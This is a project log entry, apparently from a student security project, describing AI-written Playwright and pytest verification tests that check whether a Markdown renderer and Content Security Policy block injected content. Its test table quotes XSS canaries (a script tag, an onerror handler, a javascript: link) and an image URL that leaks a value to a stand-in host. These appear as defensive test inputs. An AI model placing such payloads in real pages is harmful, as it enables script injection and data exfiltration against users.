# A8: T-09 and T-10 verification tests (browser layer)

- **Author:** A (@JoudyElGayar)
- **Date finished:** 2026-12-01
- **PR / commits:** PR not opened yet; commit on branch `A/A8-verification-T09-T10` (from `main` at `2ada4cb`)
- **Threats / controls:** T-09, T-10; C07 (the browser layer: SafeMarkdown and the §10 CSP)
- **Feeds report sections:** §3 (verification evidence), traceability matrix
- **AI assistance:** Claude Code (desktop app, Claude Opus 5.5) wrote the tests, the helper and this entry, under A's direction. A asked for the T-09 and T-10 verification tests before the 4 Dec freeze.

## What was done

- **`tests/verification/test_T09_browser_image.py` and `test_T10_xss.py`:** the plan's T-09 and T-10 tests, with full `@verification` metadata (B's framework, #27). They record `observed` and `evidence` for the report.
- **`frontend/e2e-verification/browser-layer.spec.ts`** with **`frontend/playwright.verification.config.ts`:** runs the **production** build under `vite preview`, which sends the exact §10 security headers, and stubs `/api` in the browser.
  - The stub is a signed-in student whose released feedback carries the plan's canaries.
  - It **bypasses D's server filter**, so the browser layer is tested alone, as the plan asks.
- **`tests/support/browser_layer.py`:** runs that Playwright suite once per pytest session and gives each verification test its result. It skips, with the reason, when Node, `node_modules` or a Playwright browser is missing.

## What the tests prove

| Test | Canary (in released feedback) | Asserted |
|---|---|---|
| T-09 | `![x](https://canary.example/?d=CANARY-T09-4e2f)` | no request to `canary.example`; no `<img>` with that source; the text "[image removed: x]" shown; CSP `img-src 'self' data:` on the page; no CSP violations |
| T-10 | `CANARY-T10-a1b2 <script>window.CANARY_T10=1</script> <img src=x onerror=…> [click](javascript:window.CANARY_T10=1)` | `window.CANARY_T10` undefined after rendering **and clicking** the link; no `<script>` in the page content; no `[onerror]`; no `javascript:` links; CSP `script-src 'self'`; no CSP violations or page errors |

## Decisions

| Decision | Alternatives considered | Why |
|---|---|---|
| Drive the npm Playwright already pinned in `frontend/` from pytest | Add Python Playwright (`playwright` from PyPI) | No new dependency: `@playwright/test` 1.65.1 is admission-checked (A8 prep) and its Chromium is installed. One fewer supply-chain entry for E's SBOM |
| Production build with the §10 headers, API stubbed in the browser | Wait for the real web app and write feedback into the database | The plan's T-09 and T-10 rows test the browser layer **alone** ("bypassing D's server filter"). Stubbing achieves exactly that today, and the CSP comes from the same §10 header list the `web` service must send |
| Assert on evidence (request log, DOM counts, header, `CANARY_T10`) and record it | Pass/fail only | B2 rules 5–7: assert on evidence and record `observed` |
| A separate Playwright config and folder (`e2e-verification/`) | Reuse `e2e/` (the mock dev server) | `e2e/` runs the dev build with the mock, without the CSP; verification must use the production build and headers |

## Deviations from the plan or `01-interfaces.md`

The plan names these as Python tests that "drive Playwright"; they do, through the pinned npm Playwright rather than a Python binding. `01-interfaces.md` is unchanged. The `location` metadata points at the code under test: `SafeMarkdown.tsx`, `vite.config.ts:SECURITY_HEADERS` and `eslint.config.js:NO_HTML_SINKS`.

## Evidence

- `pytest tests/verification/test_T09_browser_image.py tests/verification/test_T10_xss.py`: **2 passed**. Recorded `observed`:
  - **T-09:** "0 requests to canary.example, 0 canary <img>, CSP img-src 'self' present=True, 0 CSP violations".
  - **T-10:** "CANARY_T10 set=False, 0 scripts and 0 onerror in the page, 0 javascript: links, CSP script-src 'self' present=True, 0 CSP violations".
- **Sabotage check** (temporary, restored with `git checkout`): with `SafeMarkdown`'s image override removed, the URL filter set to identity and any link allowed, **both tests failed**. Restored: 2 passed.
- **`scripts/check_coverage.py --results`:** T-09 and T-10 show **covered** (`yes`), and no threat assigned to A is still missing.
- **Gates:** `make lint` passes. `make test`: pytest 125 passed, 61 skipped (database and live tests); Vitest 113 passed. `make pins`: PASS.

## Open items

- **CI (E):** the `db-tests` job runs `tests/verification` but has no Node or browser, so these two tests **skip in CI**, and after the 4 Dec freeze the coverage gate counts only passing tests. The job needs `actions/setup-node` (Node 22, pinned like the `frontend` job), then `npm ci --ignore-scripts` and `npx playwright install --with-deps chromium` in `frontend/`, before pytest. `.github/` is E's area.
- **When the `web` service exists:** add a check that its real responses carry the same §10 CSP. The browser layer is already covered here.
